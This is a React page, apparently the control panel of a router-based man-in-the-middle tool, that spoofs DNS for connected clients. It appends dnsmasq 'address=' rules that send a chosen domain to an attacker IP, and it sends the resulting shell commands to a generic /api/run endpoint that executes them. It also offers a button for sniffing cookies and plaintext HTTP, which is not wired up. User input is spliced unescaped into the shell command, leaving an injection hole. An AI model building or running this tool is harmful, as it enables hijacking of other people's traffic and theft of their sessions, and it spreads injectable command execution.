"use client";
import React, { useState } from 'react';

export default function MitmPage() {
  const [dnsActive, setDnsActive] = useState(false);
  const [targetDomain, setTargetDomain] = useState('google.com');
  const [redirectIp, setRedirectIp] = useState('192.168.8.1');
  const [loading, setLoading] = useState(false);
  const [status, setStatus] = useState('');

  const toggleDnsSpoof = async () => {
    setLoading(true);
    const command = dnsActive 
        ? "sed -i '/address=/d' /etc/dnsmasq.conf && /etc/init.d/dnsmasq restart"
        : `echo "address=/${targetDomain}/${redirectIp}" >> /etc/dnsmasq.conf && /etc/init.d/dnsmasq restart`;
    
    try {
      const res = await fetch('/api/run', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ command })
      });
      if (res.ok) {
        setDnsActive(!dnsActive);
        setStatus(dnsActive ? 'DNS Spoofing Stopped' : `Spoofing ${targetDomain} to ${redirectIp}`);
      }
    } catch (e) {
      setStatus('Failed to execute.');
    } finally {
      setLoading(false);
    }
  };

  return (
    <div style={{ padding: '20px', maxWidth: '800px', margin: '0 auto' }}>
      <h1>Man in the Middle</h1>
      <p style={{ color: '#aaa', marginBottom: '30px' }}>Intercept and manipulate client traffic.</p>

      <div style={{ background: '#1e1e1e', padding: '25px', borderRadius: '12px', marginBottom: '30px' }}>
          <h3 style={{ margin: '0 0 15px 0' }}>DNS Spoofing (DNSmasq)</h3>
          {!dnsActive && (
              <div style={{ display: 'grid', gridTemplateColumns: '1fr 1fr', gap: '15px', marginBottom: '20px' }}>
                  <div>
                      <label style={{ fontSize: '12px', color: '#888' }}>Target Domain</label>
                      <input 
                        type="text" 
                        value={targetDomain}
                        onChange={(e) => setTargetDomain(e.target.value)}
                        style={{ width: '100%', padding: '10px', background: '#2c2c2c', border: '1px solid #444', color: '#fff', borderRadius: '4px' }}
                      />
                  </div>
                  <div>
                      <label style={{ fontSize: '12px', color: '#888' }}>Redirect IP</label>
                      <input 
                        type="text" 
                        value={redirectIp}
                        onChange={(e) => setRedirectIp(e.target.value)}
                        style={{ width: '100%', padding: '10px', background: '#2c2c2c', border: '1px solid #444', color: '#fff', borderRadius: '4px' }}
                      />
                  </div>
              </div>
          )}
          <button 
            onClick={toggleDnsSpoof}
            disabled={loading}
            style={{ 
              width: '100%', 
              padding: '12px', 
              borderRadius: '8px', 
              backgroundColor: dnsActive ? '#ff1744' : '#00e5ff', 
              color: dnsActive ? '#fff' : '#000',
              border: 'none',
              fontWeight: 'bold',
              cursor: 'pointer'
            }}
          >
            {loading ? 'Working...' : (dnsActive ? 'STOP DNS SPOOF' : 'START DNS SPOOF')}
          </button>
          {status && <p style={{ marginTop: '15px', color: '#00e5ff', fontSize: '14px' }}>{status}</p>}
      </div>

      <div style={{ background: '#1e1e1e', padding: '25px', borderRadius: '12px' }}>
          <h3 style={{ margin: '0 0 15px 0' }}>Live Sniffer (TCPDump)</h3>
          <p style={{ color: '#888', fontSize: '14px', marginBottom: '20px' }}>Sniff plaintext HTTP requests and cookies from connected clients.</p>
          <button 
            style={{ 
              width: '100%', 
              padding: '12px', 
              borderRadius: '8px', 
              backgroundColor: '#2979ff', 
              color: '#fff', 
              border: 'none',
              fontWeight: 'bold'
            }}
          >
            LAUNCH SNIFFER
          </button>
      </div>
    </div>
  );
}
